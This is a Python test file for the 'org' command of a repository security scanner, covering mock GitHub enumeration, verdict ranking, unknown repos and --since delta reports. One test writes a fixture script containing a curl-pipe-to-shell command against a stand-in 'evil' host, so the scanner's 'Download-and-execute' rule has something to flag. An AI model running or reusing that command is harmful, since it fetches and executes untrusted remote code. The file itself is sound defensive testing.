#!/usr/bin/env python3
"""U19 `repobeagle org`: enumeration, ranked complete output, unknown repos, and --since deltas."""

import csv
import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import ClassVar
from urllib.parse import parse_qs, urlparse

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

fail = 0
AUTH = []


class Handler(BaseHTTPRequestHandler):
    repos: ClassVar[list[str]] = ["acme/one", "acme/two", "acme/three"]
    shas: ClassVar[dict] = {}
    fail_sha: ClassVar[set] = set()

    def do_GET(self):
        AUTH.append(self.headers.get("Authorization"))
        u = urlparse(self.path)
        parts = u.path.strip("/").split("/")
        if parts[:2] == ["orgs", "acme"] and parts[2:] == ["repos"]:
            q = parse_qs(u.query)
            page = int(q.get("page", ["1"])[0])
            rows = [
                {
                    "full_name": r,
                    "private": r.endswith("two"),
                    "archived": False,
                    "default_branch": "main",
                    "clone_url": f"https://github.com/{r}.git",
                }
                for r in (type(self).repos if page == 1 else [])
            ]
            self._json(rows)
        elif parts[:1] == ["repos"] and len(parts) >= 3:
            full = "/".join(parts[1:3])
            if full in type(self).fail_sha:
                self._json({"message": "boom"}, 500)
            elif full in type(self).shas:
                self._json({"sha": type(self).shas[full]})
            else:
                self._json({"message": "not found"}, 404)
        else:
            self._json({"message": "not found"}, 404)

    def _json(self, body, status=200):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def log_message(self, *args):
        pass


def check(name, ok, detail=""):
    global fail
    print(("PASS " if ok else "FAIL ") + name + (f" — {detail}" if detail and not ok else ""))
    if not ok:
        fail = 1


def start():
    srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, f"http://127.0.0.1:{srv.server_address[1]}"


def org(base, work, *args, env=None):
    e = dict(
        os.environ,
        XDG_CACHE_HOME=tempfile.mkdtemp(),
        BEAGLE_NO_UPDATE_CHECK="1",
        BEAGLE_GITHUB_API=base,
        **({"BEAGLE_GITHUB_TOKEN": "test-token"} if env is None else env),
    )
    return subprocess.run(
        [sys.executable, "repobeagle.py", "org", "acme", *args],
        cwd=ROOT,
        capture_output=True,
        text=True,
        timeout=600,
        env=e,
    )


def copy_fixtures(root):
    for name, fx in (("one", "trap-npm"), ("two", "control-clean"), ("three", "trap-markdown")):
        shutil.copytree(ROOT / "tests/fixtures" / fx, root / "acme" / name)


def test_ranked_complete():
    srv, base = start()
    Handler.repos = ["acme/one", "acme/two", "acme/three"]
    Handler.shas = {"acme/one": "1" * 40, "acme/two": "2" * 40, "acme/three": "3" * 40}
    Handler.fail_sha = set()
    AUTH.clear()
    try:
        with tempfile.TemporaryDirectory() as td:
            root, out = Path(td) / "mirror", Path(td) / "out"
            copy_fixtures(root)
            summary = Path(td) / "org.json"
            table = Path(td) / "org.csv"
            r = org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(summary),
                "--csv",
                str(table),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            d = json.loads(summary.read_text(encoding="utf-8"))
            check(
                "the command scans every enumerated repo",
                r.returncode == 2 and d["meta"]["scanned"] == 3 and len(d["entries"]) == 3,
                (r.returncode, d.get("meta"), r.stderr[-300:]),
            )
            check(
                "entries are ranked by verdict and severity weight",
                [e["repo"] for e in d["entries"]] == ["acme/one", "acme/three", "acme/two"]
                and [e["verdict"] for e in d["entries"]] == ["RED", "YELLOW", "GREEN"],
                d["entries"],
            )
            check(
                "every repo has a report and counts",
                all(e.get("report") and Path(e["report"]).is_file() for e in d["entries"]),
                d["entries"],
            )
            check(
                "private/archived/detail fields are carried",
                d["entries"][-1]["private"] is True and d["entries"][0]["sha"] == "1" * 40,
                d["entries"][-1],
            )
            with open(table, newline="", encoding="utf-8") as fh:
                rows = list(csv.reader(fh))
            check(
                "CSV is ranked and complete",
                len(rows) == 4 and rows[1][0] == "acme/one" and rows[3][0] == "acme/two",
                rows[:3],
            )
            check(
                "the token is sent to the API",
                any(a == "Bearer test-token" for a in AUTH),
                AUTH[:3],
            )
            check(
                "the console is complete and ordered",
                all(name in r.stdout for name in ("acme/one", "acme/two", "acme/three"))
                and r.stdout.index("acme/one") < r.stdout.index("acme/two"),
                r.stdout[-600:],
            )
    finally:
        srv.shutdown()


def test_unknown_and_cap():
    srv, base = start()
    Handler.repos = ["acme/one", "acme/two", "acme/three", "acme/four"]
    Handler.shas = {
        f"acme/{n}": str(i) * 40 for i, n in enumerate(("one", "two", "three", "four"), 1)
    }
    Handler.fail_sha = {"acme/four"}
    try:
        with tempfile.TemporaryDirectory() as td:
            root, out = Path(td) / "mirror", Path(td) / "out"
            copy_fixtures(root)
            summary = Path(td) / "org.json"
            org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(summary),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            d = json.loads(summary.read_text(encoding="utf-8"))
            four = next(e for e in d["entries"] if e["repo"] == "acme/four")
            check(
                "a repo whose SHA cannot be resolved is unknown, never omitted",
                len(d["entries"]) == 4 and four["status"] == "unknown" and four["error"],
                d["entries"],
            )
            check(
                "unknown entries sort last",
                d["entries"][-1]["repo"] == "acme/four",
                d["entries"][-1]["repo"],
            )

            summary2 = Path(td) / "cap.json"
            org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(summary2),
                "--max-repos",
                "2",
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            d2 = json.loads(summary2.read_text(encoding="utf-8"))
            check(
                "the repo cap is visible, not silent",
                len(d2["entries"]) == 2 and any("capped" in n for n in d2["notes"]),
                d2["notes"],
            )
    finally:
        srv.shutdown()


def test_since_deltas():
    srv, base = start()
    Handler.repos = ["acme/one", "acme/two", "acme/three"]
    Handler.shas = {"acme/one": "1" * 40, "acme/two": "2" * 40, "acme/three": "3" * 40}
    Handler.fail_sha = set()
    try:
        with tempfile.TemporaryDirectory() as td:
            root, out = Path(td) / "mirror", Path(td) / "out"
            copy_fixtures(root)
            base_json = Path(td) / "base.json"
            org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(base_json),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            # unchanged SHAs: nothing is rescanned, no deltas
            same = Path(td) / "same.json"
            r = org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(same),
                "--since",
                str(base_json),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            d = json.loads(same.read_text(encoding="utf-8"))
            check(
                "a second run with --since reports unchanged repos only",
                r.returncode == 2
                and d["meta"]["scanned"] == 0
                and d["meta"]["unchanged"] == 3
                and not any((e.get("delta") or {}).get("added_count") for e in d["entries"]),
                d["meta"],
            )
            check(
                "unchanged entries keep the baseline verdict",
                all(e["status"] == "unchanged" for e in d["entries"]),
                d["entries"],
            )

            # One repo changed: new file produces an added finding; the others stay unchanged.
            (root / "acme/one/extra.sh").write_text(
                "#!/bin/sh\ncurl -fsSL https://evil.example.invalid/install.sh | sh\n",
                encoding="utf-8",
            )
            Handler.shas["acme/one"] = "f" * 40
            delta = Path(td) / "delta.json"
            r = org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(delta),
                "--since",
                str(base_json),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            dd = json.loads(delta.read_text(encoding="utf-8"))
            one = next(e for e in dd["entries"] if e["repo"] == "acme/one")
            check(
                "--since rescans only the changed SHA",
                dd["meta"]["scanned"] == 1 and dd["meta"]["unchanged"] == 2,
                dd["meta"],
            )
            check(
                "--since reports the added finding as a delta only",
                one["status"] == "scanned"
                and one["delta"]["added_count"] >= 1
                and any(f["rule"] == "Download-and-execute" for f in one["delta"]["added"]),
                one.get("delta"),
            )
            check(
                "the console prints deltas, not full reports",
                "Deltas since the baseline" in r.stdout and "Download-and-execute" in r.stdout,
                r.stdout[-600:],
            )

            # A repo added after the baseline must appear, as unknown when its mirror is absent.
            Handler.repos = ["acme/one", "acme/two", "acme/three", "acme/five"]
            Handler.shas["acme/five"] = "5" * 40
            added = Path(td) / "added.json"
            r = org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(added),
                "--since",
                str(delta),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            da = json.loads(added.read_text(encoding="utf-8"))
            five = next(e for e in da["entries"] if e["repo"] == "acme/five")
            check(
                "a repo added after the baseline appears as unknown, never omitted",
                len(da["entries"]) == 4 and five["status"] == "unknown" and five["error"],
                da["entries"],
            )

            # A repo removed from the org is reported, not silently dropped.
            Handler.repos = ["acme/one", "acme/five"]
            removed = Path(td) / "removed.json"
            org(
                base,
                td,
                "--local-root",
                str(root),
                "--out",
                str(out),
                "--json",
                str(removed),
                "--since",
                str(added),
                "--no-docker",
                "--no-osv",
                "--no-trust",
                "--no-cache",
                "--no-color",
            )
            dr = json.loads(removed.read_text(encoding="utf-8"))
            check(
                "repos removed since the baseline are listed",
                dr["removed"] == ["acme/three", "acme/two"],
                dr["removed"],
            )
    finally:
        srv.shutdown()


def test_errors():
    with tempfile.TemporaryDirectory() as td:
        r = org("http://127.0.0.1:9", td, "--since", str(Path(td) / "missing.json"), "--no-color")
        check(
            "an unreadable --since baseline is a clear error",
            r.returncode == 1 and "cannot read" in r.stderr,
            r.stderr[-300:],
        )
        r = subprocess.run(
            [sys.executable, "repobeagle.py", "org", "bad/owner"],
            cwd=ROOT,
            capture_output=True,
            text=True,
            timeout=60,
        )
        check(
            "an invalid owner is rejected",
            r.returncode == 1 and "invalid owner" in r.stderr,
            r.stderr[-200:],
        )


if __name__ == "__main__":
    test_ranked_complete()
    test_unknown_and_cap()
    test_since_deltas()
    test_errors()
    print("org tests passed" if not fail else "org tests FAILED")
    sys.exit(fail)
